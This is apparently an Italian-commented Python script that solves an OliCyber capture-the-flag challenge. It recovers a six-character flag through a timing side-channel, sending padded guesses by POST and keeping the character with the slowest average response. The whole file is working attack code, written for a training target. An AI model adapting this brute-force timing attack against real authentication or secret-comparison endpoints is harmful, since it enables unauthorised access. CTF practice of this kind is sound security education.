import requests
import time
import string
import statistics

URL = "http://time-is-key.challs.olicyber.it/vulnerable.php"  # <-- metti qui l'URL corretto
FLAG_LEN = 6

# Caratteri candidati: aggiungi/togli in base a cosa ti aspetti
CHARSET = string.ascii_letters + string.digits + "_{}-!@#$%^&*()"

def measure(candidate_prefix):
    """Invia il prefisso e restituisce il tempo di risposta in secondi."""
    data = {"flag": candidate_prefix}
    start = time.time()
    r = requests.post(URL, data=data, timeout=10)
    elapsed = time.time() - start
    return elapsed

def find_next_char(known_prefix):
    """Trova il prossimo carattere misurando i tempi per ogni candidato."""
    timings = []
    for ch in CHARSET:
        candidate = known_prefix + ch
        # Padding: il server richiede lunghezza esattamente 6.
        # Riempiamo con un carattere qualsiasi (es. 'A') per arrivare a 6.
        payload = candidate + "A" * (FLAG_LEN - len(candidate))
        # Misura media su N tentativi per ridurre il rumore
        N = 3
        samples = []
        for _ in range(N):
            samples.append(measure(payload))
        avg = statistics.mean(samples)
        timings.append((avg, ch))
        print(f"  {ch!r}: {avg:.3f}s")
    # Il carattere corretto è quello con tempo medio più alto
    timings.sort(reverse=True)
    best_avg, best_ch = timings[0]
    print(f"  -> scelto {best_ch!r} ({best_avg:.3f}s)")
    return best_ch

def main():
    flag = ""
    for pos in range(FLAG_LEN):
        print(f"[*] Posizione {pos}, prefisso noto: {flag!r}")
        flag += find_next_char(flag)
        print(f"[+] Flag parziale: {flag}")
    print(f"\n[+] FLAG: {flag}")

if __name__ == "__main__":
    main()